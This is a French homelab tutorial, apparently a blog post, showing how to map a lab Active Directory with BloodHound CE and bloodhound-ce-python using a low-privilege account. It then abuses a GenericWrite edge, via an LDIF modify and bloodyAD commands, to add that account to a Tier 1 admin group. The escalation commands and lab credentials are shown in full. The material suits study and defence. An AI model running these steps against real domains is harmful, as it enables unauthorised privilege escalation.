---
title: "GenericWrite  Abuse  avec BloodHound"
description: "Comment abuser du GenericWrite sur un objet groupe"
date: 2026-11-20
status: WIP
featured: true
order: 2
stack: ["Active Directory", "Windows Server 2022", "KVM/libvirt"]
---




### Ce que fait BloodHound

AD est un annuaire de milliers d'objets (users, groupes, machines) reliés par des relations : appartenance, droits (ACL), sessions ouvertes etc... . Ces relations sont dispersées dans les attributs, les descripteurs de sécurité et les machines elles-mêmes. BloodHound les transforme en **graphe** :

- **Nœuds** : utilisateurs, groupes, ordinateurs, OU, domaines.
- **Arêtes** (edges) : `MemberOf`, `GenericWrite`, `AdminTo`, `HasSession`, etc.
- **Question posée** : « existe-t-il un chemin d'arêtes entre cet objet et un objet de grande valeur ? »

Le flux se fait en trois temps :

1. Un **collecteur** interroge l'AD, puis écrit des fichiers JSON dans un zip.
2. Le zip est **ingéré** dans la base de données de BloodHound.
3. L'**interface web** interroge le graphe.

Le collecteur ne fait aucune attaque. Il pose des requêtes de lecture avec un compte de domaine ordinaire. C'est pourquoi un simple compte à bas privilège suffit à cartographier tout le domaine.

### Les trois collecteurs

| Collecteur             | Où il tourne   | Remarque                                                             |
| ---------------------- | -------------- | -------------------------------------------------------------------- |
| SharpHound             | Windows (.NET) | Le collecteur officiel, le plus complet                              |
| `bloodhound-ce-python` | Linux          | Celui qu'on utilise, car il n'exige aucune machine jointe au domaine |
| RustHound-CE           | Linux          | Alternative rapide en Rust                                           |


Notre machine attaquante sera l'hôte Kali 


### Déployer BloodHound CE (Docker sur Kali)

Docker et Compose sont déjà propres chez toi, donc on enchaîne.

bash

```bash
mkdir -p ~/bloodhound && cd ~/bloodhound
curl -L https://ghst.ly/getbhce -o docker-compose.yml
docker compose pull
docker compose up -d
```


Le fichier lance trois services :

- **graph-db** : neo4j, la base de graphe.
- **app-db** : PostgreSQL, qui stocke utilisateurs, paramètres et métadonnées d'ingestion.
- **bloodhound** : l'application web et l'API, sur le port 8080.

Récupère ensuite le mot de passe initial, généré aléatoirement au premier démarrage :

![](/images/projects/ad/ad-homelab-1/bloodhound-1.png)

Apres on s'authentifie sur le portail web  http://localhost:8080/ui/login   avec email : admin@example.com et password : trouvé plus haut 

Chnager son mot de passe pour les prochaines fois :


![](/images/projects/ad/ad-homelab-1/bloodhound-2.png)



### Lancer la collecte

bash

```bash
sudo apt install bloodhound-ce-python
```

Vérifie d'abord que la commande répond : `bloodhound-ce-python -h`.


==🔴Un seul compte de domaine trouvé ou compromis  nous  suffit   pour cartographier tout le domaine== 

ici nous avons  à notre disposition  dcorner:aduser

bash

```bash
cd ~/bloodhound
bloodhound-ce-python -d corp.lab -u dcorner -p 'aduser@2022' \
  -dc dc01.corp.lab -ns 192.168.10.10 -c All --zip
```

- `-d corp.lab` : le domaine à cartographier.
- `-u` / `-p` : l'identité utilisée pour interroger l'annuaire. Le compte `dcorner` suffit, car il est un simple _Authenticated User_ qui peut lire presque tout en LDAP. C'est le réalisme de l'exercice.

- `-dc dc01.corp.lab` : le contrôleur de domaine à interroger. Mets bien le **FQDN** et non l'IP. Kerberos et SPN en dépendent, comme tu l'as vu avec le souci `ldap/localhost`.

- `-ns 192.168.10.10` : serveur DNS à utiliser. L'outil utilise sa propre résolution DNS (bibliothèque Python), donc on lui donne le DC pour qu'il retrouve les machines du domaine.

- `-c All` : méthodes de collecte. Voir ci-dessous.
- `--zip` : regroupe tous les JSON dans un seul zip prêt pour l'ingestion.


**Méthodes de collecte** (`-c`) :

- `Group` : appartenances aux groupes.
- `ObjectProps` : attributs des objets.
- `ACL` : droits sur les objets. 
- `Container` : OU et conteneurs.
- `Trusts` : relations d'approbation, utile pour la suite de ton programme HTB.
- `LocalAdmin` et `Session` : ces deux-là ne passent **pas** par LDAP. Le collecteur se connecte aux machines (SMB/RPC) pour savoir qui est admin local et qui a une session ouverte.
- `DCOnly` : tout ce qui se fait via le DC uniquement.
- `All` : tout, y compris ce qui touche les machines.

```INFO: BloodHound.py for BloodHound Community Edition
INFO: Found AD domain: corp.lab
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
INFO: Connecting to LDAP server: dc01.corp.lab
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 3 computers
INFO: Connecting to LDAP server: dc01.corp.lab
INFO: Found 9 users
INFO: Found 61 groups
INFO: Found 2 gpos
INFO: Found 4 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: WS01.corp.lab
INFO: Querying computer: SRV01.corp.lab
INFO: Querying computer: DC01.corp.lab
INFO: Done in 00M 08S
INFO: Compressing output into 20261129032120_bloodhound.zip
```


20261129032120_bloodhound.zip    : zip des json prêt à être ingérer 

### Ingérer et lire le graphe

Dans  le pannel admininstration , uploadons le zip  puis attendons que l'ingestion passe à ==🟢complete==

![](/images/projects/ad/ad-homelab-1/bloodhound-3.png)

Dans l'onglet Explore cherchons dcorner dans la barre de recherche puis dans la page latérale ,
dcorner appartient à 8 groupes  son attribut ==🟡Member Of==  le montre 

![](/images/projects/ad/ad-homelab-1/bloodhound-4.png)

un peu plus bas , Bloodhound utilise  le tag ==🟡Outbound Object control== pour indiquer les objets
( ici GG_TIER1_ADMINS@CORP.LAB ) sur lequel dcorner a un accès . 

![](/images/projects/ad/ad-homelab-1/bloodhound-5.png)

Ce droit  dont dcorner a indirectement sur GG_TIER1_ADMIN@CORP.LAB  est le ==🟡GenericWrite==
et bloodhound nous montre comment l 'exploiter . L 'onglet Linux Abuse explique comment abuser de ce droit sur linux.

![](/images/projects/ad/ad-homelab-1/bloodhound-6.png)

### La requête Cypher brute (onglet Explore → Cypher)

Pour vérifier spécifiquement que l'arête `GenericWrite` est bien en base, indépendamment de l'UI :

cypher

```cypher
MATCH p=(u:User {name:'DCORNER@CORP.LAB'})-[:MemberOf*1..]->(g1:Group)-[:GenericWrite]->(g2:Group)
RETURN p
```

![](/images/projects/ad/ad-homelab-1/bloodhound-7.png)

### Mécanique exacte

`GenericWrite` sur un objet groupe donne le droit d'écrire **tous** ses attributs non protégés  y compris `member`. Un groupe de sécurité AD stocke ses membres comme une liste de DN dans cet attribut, côté objet **groupe**, pas côté **utilisateur** (contrairement à ce qu'on pourrait croire, l'utilisateur n'a pas de liste "mes groupes" modifiable directement  `memberOf` est calculé en retour).

Donc pour ajouter `dcorner` à `GG_Tier1_Admins`, l'opération est un **LDAP modify** de type `ADD` sur l'attribut `member` de l'objet `GG_Tier1_Admins`, avec pour valeur le DN complet de `dcorner` :

```
dn: CN=GG_Tier1_Admins,OU=Groups,DC=corp,DC=lab
changetype: modify
add: member
member: CN=dcorner,CN=Users,DC=corp,DC=lab
```

Aucune attaque de mot de passe, aucun exploit : c'est une écriture légitime au sens du protocole, juste faite par un compte qui n'aurait pas dû avoir ce droit.

### Réalisons l'opération Avec bloodyAD 

bash

```bash
sudo apt install bloodyad   # si pas déjà présent
bloodyad --host dc01.corp.lab -d corp.lab -u dcorner -p 'aduser@2022' \
  add groupMember GG_Tier1_Admins dcorner
```

- `--host` : le DC, en FQDN (même raison que pour la collecte : SPN/Kerberos).
- `add groupMember <groupe> <membre>` : bloodyAD résout lui-même les DN à partir des noms, pas besoin de les taper.

### Vérification

bash

```bash
bloodyad --host dc01.corp.lab -d corp.lab -u dcorner -p 'aduser@2022' \
  get object GG_Tier1_Admins --attr member
```

![](/images/projects/ad/ad-homelab-1/bloodhound-8.png)

==🟡CN=GG_Tiers1_Admins==  pour dcorner , l'opération à donc marché .


Conclusion 

BloodHound a révélé, par simple lecture LDAP avec un compte bas-privilège, le chemin `dcorner → GG_HelpDesk → GG_HelpDesk_L1 —==🔴GenericWrite==→ GG_Tier1_Admins`. Ce `GenericWrite` donnait le droit d'écrire l'attribut `member` du groupe cible, ce qui a permis à `dcorner` de s'y ajouter lui-même via `bloodyAD`, sans exploit ni mot de passe cassé.
